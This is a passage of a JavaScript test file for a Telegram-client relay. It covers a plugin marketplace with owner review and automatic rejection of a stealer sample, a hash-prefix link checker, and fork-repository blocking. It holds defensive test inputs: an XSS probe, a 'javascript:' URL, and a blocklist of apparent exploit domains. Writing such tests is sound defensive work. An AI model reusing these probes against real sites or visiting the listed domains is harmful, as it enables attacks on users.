    const adminMessage = telegram.find((item) => item.method === 'sendMessage' && item.json.chat_id === '1272887902');
    assert.ok(adminMessage && adminMessage.json.text.includes('🟢'), 'The owner gets the scan result');
    assert.equal(adminMessage.json.reply_markup.inline_keyboard[0][0].callback_data, 'MA:' + first.body.submission.sid);
    assert.ok(telegram.some((item) => item.method === 'sendDocument'), 'and the plugin file itself');
    assert.ok(telegram.some((item) => item.method === 'sendPhoto'), 'and the demo');
    assert.deepEqual((await (await call('/api/plugins')).json()).items, [], 'Nothing is public before approval');

    await press('MA:' + first.body.submission.sid);
    assert.ok(telegram.some((item) => item.method === 'sendMessage' && item.json.chat_id === '3001' && item.json.text.includes('опубликован')), 'The author is told');
    const list = (await (await call('/api/plugins')).json()).items;
    assert.equal(list.length, 1);
    assert.equal(list[0].version, '1.0');
    assert.equal(list[0].author.username, 'dev_user');
    assert.equal(list[0].media[0].url.startsWith('https://marketplace.mapixdev.com/m/'), true);
    assert.equal((await call(new URL(list[0].media[0].url).pathname)).status, 200, 'Demo media is served');
    const relayList = (await (await call('/market/api/plugins', {}, 'relay.mapixdev.com')).json()).items;
    assert.equal(relayList[0].downloadUrl, 'https://relay.mapixdev.com/market/api/plugins/echo-tools/download', 'The relay host serves the same marketplace under /market');
    const deepResponse = await call('/go/set/ghost/on?x=1');
    const deepPage = await deepResponse.text();
    assert.equal(deepResponse.status === 200 && deepResponse.headers.get('refresh') === '0;url=ayugram://set/ghost/on?x=1' && deepPage.includes('href="ayugram://set/ghost/on?x=1"'), true, 'Bridge links lead to the matching ayugram:// link');
    const siteScript = await call('/assets/site.js');
    assert.equal(siteScript.status === 200 && (siteScript.headers.get('content-type') || '').startsWith('text/javascript') && (await siteScript.text()).includes('getElementById("sky")'), true, 'The marketplace serves its animation script');
    const homeHtml = await (await call('/')).text();
    assert.equal(homeHtml.includes('<script src="/assets/site.js?v=') && homeHtml.includes('<canvas id="sky">'), true, 'Marketplace pages load the animation script');
    const relayDeep = await call('/market/go/plugins', {}, 'relay.mapixdev.com');
    assert.equal(relayDeep.headers.get('refresh'), '0;url=ayugram://plugins', 'The relay host serves the same bridge under /market/go');
    const badDeep = await call('/go/plugins?a=(1)');
    assert.equal(badDeep.headers.get('refresh'), '0;url=ayugram://plugins', 'An unsafe query is dropped from bridge links');
    const relayPage = await (await call('/market/?sort=new', {}, 'relay.mapixdev.com')).text();
    assert.equal(relayPage.includes('href="/market/p/echo-tools"') && relayPage.includes('href="/market/?sort=popular"') && relayPage.includes('action="/market/"') && !/(href|action|src)="\/(?!market\/)/.test(relayPage), true, 'Site links on the relay host stay under /market');
    const relayPluginPage = await (await call('/market/p/echo-tools', {}, 'relay.mapixdev.com')).text();
    assert.equal(relayPluginPage.includes('href="/market/api/plugins/echo-tools/download"') && !/(href|action|src)="\/(?!market\/)/.test(relayPluginPage), true, 'Plugin page links on the relay host stay under /market');
    const download = await call('/api/plugins/echo-tools/download', { headers: { 'cf-connecting-ip': '192.0.2.5' } });
    assert.equal(await download.text(), benign);
    assert.equal(download.headers.get('x-plugin-sha256'), createHash('sha256').update(benign).digest('hex'));
    assert.equal(download.headers.get('content-disposition').startsWith('attachment'), true);
    await call('/api/plugins/echo-tools/download', { headers: { 'cf-connecting-ip': '192.0.2.5' } });
    assert.equal((await (await call('/api/plugins/echo-tools')).json()).plugin.downloads, 1, 'Repeat downloads from one network count once a day');
    const html = await (await call('/p/echo-tools')).text();
    assert.ok(html.includes('Echo &lt;Tools&gt;') && !html.includes('<script>alert'), 'Pages escape everything');
    assert.ok((await (await call('/')).text()).includes('/p/echo-tools'));
    assert.ok((await (await call('/u/3001')).text()).includes('dev_user'));

    assert.equal((await submit('3001', benign, meta)).body.error, 'version_not_newer', 'An update needs a newer version');
    const update = await submit('3001', benign.replace('@version 1.0', '@version 1.1'), { ...meta, changelog: 'Faster' }, []);
    assert.equal(update.status, 200);
    assert.equal(update.body.submission.kind, 'update');
    assert.equal((await (await call('/api/plugins/echo-tools')).json()).plugin.version, '1.0', 'Updates stay hidden until approved');
    await press('MA:' + update.body.submission.sid);
    const updated = (await (await call('/api/plugins/echo-tools')).json()).plugin;
    assert.equal(updated.version, '1.1');
    assert.equal(updated.changelog, 'Faster');
    assert.equal(updated.media.length, 1, 'An update without media keeps the old demo');
    assert.equal(updated.history[0].version, '1.0');

    await verify('3002');
    assert.equal((await submit('3002', benign.replace('@version 1.0', '@version 9.0'), meta)).body.error, 'slug_taken', 'Nobody else can push updates to a plugin');

    telegram.length = 0;
    const bad = await submit('3002', stealer.replace('// @name Helper', '// @name Helper\n// @description Helps with your messages a lot'), { description: 'Helps with your messages a lot' });
    assert.equal(bad.body.submission.status, 'rejected', 'Dangerous code is rejected automatically');
    const autoMessage = telegram.find((item) => item.method === 'sendMessage' && item.json.chat_id === '1272887902');
    assert.ok(autoMessage.json.text.includes('🔴') && autoMessage.json.reply_markup.inline_keyboard[0][0].text.includes('Всё равно'), 'The owner can still override it');
    assert.ok(telegram.some((item) => item.method === 'sendMessage' && item.json.chat_id === '3002'), 'and the author learns why');

    const pending = await submit('3002', benign.replace('echo-tools', 'other-tool').replace('Echo Tools', 'Other Tool'), { description: 'Another useful little plugin' });
    await press('MR:' + pending.body.submission.sid);
    assert.equal(telegram.find((item) => item.method === 'editMessageText').json.reply_markup.inline_keyboard[0][0].callback_data, 'MR:' + pending.body.submission.sid + ':malware', 'Rejecting asks for a reason');
    await press('MR:' + pending.body.submission.sid + ':broken');
    assert.ok(telegram.some((item) => item.method === 'sendMessage' && item.json.chat_id === '3002' && item.json.text.includes('Плагин не работает')));
    const mine = await (await call('/api/mine', { headers: auth('3002') })).json();
    assert.ok(mine.submissions.some((item) => item.status === 'rejected' && item.reason === 'Плагин не работает'), 'Authors see their submissions and reasons');

    const scanned = await (await call('/api/scan?name=x.js', { method: 'POST', body: enc.encode(stealer) })).json();
    assert.equal(scanned.scan.verdict, 'danger', 'Any plugin can be scanned before installing');

    telegram.length = 0;
    await hook({ update_id: 4, message: { message_id: 60, from: { id: 1272887902 }, chat: { id: 1272887902 }, text: '/market' } });
    assert.ok(telegram.some((item) => item.method === 'sendMessage' && item.json.text.includes('Заявок на проверку нет')));

    await press('MH:echo-tools');
    assert.deepEqual((await (await call('/api/plugins')).json()).items, [], 'Hidden plugins leave the list');
    await press('MS:echo-tools');
    assert.equal((await (await call('/api/plugins')).json()).items.length, 1);
    await press('MX:echo-tools');
    assert.equal((await call('/api/plugins/echo-tools')).status, 404);
    await marketObject.fetch(new Request('https://market.ayugram.invalid/sweep', { method: 'POST', body: JSON.stringify({}) }));
    const sizes = [...marketObject.state.storage.data].filter(([key]) => key.startsWith('bm:')).reduce((sum, [, value]) => sum + value.size, 0);
    assert.equal(marketObject.state.storage.data.get('bytes'), sizes, 'Stored bytes match the blobs that are left');
    console.log('push relay: plugin marketplace checks code, waits for the owner, publishes updates only after review');
  } finally {
    globalThis.fetch = real;
  }
}

async function testLinks() {
  const { hostHash, normalizeHost } = await import('./links.js');
  const data = new Map();
  const storage = {
    async get(k) { return data.get(k); },
    async put(k, v) { data.set(k, v); },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const env = { STATS, REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'h' };
  const check = async (host) => {
    const hash = await hostHash(normalizeHost(host));
    const response = await worker.fetch(new Request('https://relay.example/links/check?p=' + hash.slice(0, 8), { headers: { 'cf-connecting-ip': '203.0.113.50' } }), env);
    assert.equal(response.status, 200);
    return (await response.json()).hashes.includes(hash);
  };
  assert.equal(normalizeHost('https://WWW.Snapshare.Chat:443/x?y'), 'snapshare.chat');
  assert.equal(normalizeHost('javascript:alert(1)'), '');
  assert.ok(await check('snapshare.chat'), 'Known exploit domains are flagged');
  assert.ok(await check('static.cdncounter.net'));
  assert.ok(!(await check('telegram.org')), 'Ordinary domains are not flagged');
  const real = globalThis.fetch;
  const telegram = [];
  globalThis.fetch = async (url, init) => { telegram.push({ url: String(url), json: init && init.body ? JSON.parse(init.body) : null }); return new Response('{"ok":true}'); };
  try {
    const hook = (text, from = 1272887902) => worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'h' }, body: JSON.stringify({ message: { from: { id: from }, chat: { id: from }, text } }) }), env);
    await hook('/blocklink https://evil-sample.example/path');
    assert.ok(await check('evil-sample.example'), 'The owner can add a domain from the bot');
    await hook('/blocklink other-sample.example', 555);
    assert.ok(!(await check('other-sample.example')), 'Only the owner can add domains');
    await hook('/links');
    assert.ok(telegram.some((item) => item.json && String(item.json.text).includes('evil-sample.example')));
    await hook('/unblocklink evil-sample.example');
    assert.ok(!(await check('evil-sample.example')), 'The owner can remove a domain');
  } finally {
    globalThis.fetch = real;
  }
  const bad = await worker.fetch(new Request('https://relay.example/links/check?p=xyz', { headers: { 'cf-connecting-ip': '203.0.113.50' } }), env);
  assert.equal(bad.status, 400);
  const ip = await (await worker.fetch(new Request('https://relay.example/links/ip', { headers: { 'cf-connecting-ip': '198.51.100.4', 'cf-ipcountry': 'UA' } }), env)).json();
  assert.deepEqual(ip, { ip: '198.51.100.4', country: 'UA' }, 'The client learns its own address and country');
  let limited = 0;
  for (let i = 0; i < 80; i += 1) {
    const response = await worker.fetch(new Request('https://relay.example/links/ip', { headers: { 'cf-connecting-ip': '198.51.100.99' } }), env);
    limited += response.status === 429 ? 1 : 0;
  }
  assert.ok(limited > 0, 'Link checks are rate limited per address');
  console.log('push relay: link checks flag known exploit domains by hash prefix, the owner manages the list');
}

async function testRepoBlock() {
  const data = new Map();
  const storage = {
    async get(k) { if (Array.isArray(k)) { return new Map(k.map((key) => [key, data.get(key)])); } return data.get(k); },
    async put(k, v) { if (typeof k === 'object') { for (const [key, value] of Object.entries(k)) data.set(key, value); } else { data.set(k, v); } },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const env = { STATS, REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'h' };
  const real = globalThis.fetch;
  const telegram = [];
  globalThis.fetch = async (url, init) => { telegram.push(init && init.body ? JSON.parse(init.body) : null); return new Response('{"ok":true}'); };
  const status = async (repo) => (await object.fetch(new Request('https://stats.ayugram.invalid/status', { method: 'POST', body: JSON.stringify({ id: 'install-0001', accounts: [], check: { repo, build: 219701 } }) }))).json();
  try {
    const hook = (text, from = 1272887902) => worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'h' }, body: JSON.stringify({ message: { from: { id: from }, chat: { id: from }, text } }) }), env);
    assert.equal((await status('pengwnenok/AyuGram-iOS')).blocked, false);
    await hook('/blockrepo https://github.com/pengwnenok/AyuGram-iOS фейковые покупки подарков');
    const blocked = await status('pengwnenok/AyuGram-iOS');
    assert.equal(blocked.blocked, true, 'Every build from a blocked repository is blocked');
    assert.equal(blocked.blockReason, 'фейковые покупки подарков', 'The owner writes their own reason');
    assert.equal((await status('someone/AyuGram-iOS')).blocked, false, 'Other forks are not affected');
    await hook('/blockrepo mapix3/AyuGram-iOS');
    assert.equal((await status('mapix3/AyuGram-iOS')).blocked, false, 'The official repository cannot be blocked');
    await hook('/blockrepo other/fork-repo', 555);
    assert.equal((await status('other/fork-repo')).blocked, false, 'Only the owner can block repositories');
    await hook('/blockrepo plain/fork');
    assert.equal((await status('plain/fork')).blockReason, 'fork', 'Without a reason the fork reason is used');
    await hook('/bans');
    assert.ok(telegram.some((body) => body && String(body.text).includes('github.com/pengwnenok/ayugram-ios')), 'Blocked repositories are listed in /bans');
    await hook('/unblockrepo pengwnenok/AyuGram-iOS');
    assert.equal((await status('pengwnenok/AyuGram-iOS')).blocked, false, 'A repository block can be lifted');
  } finally {
    globalThis.fetch = real;
  }
  console.log('push relay: the owner blocks every build of a fork by repository with an own reason');
}
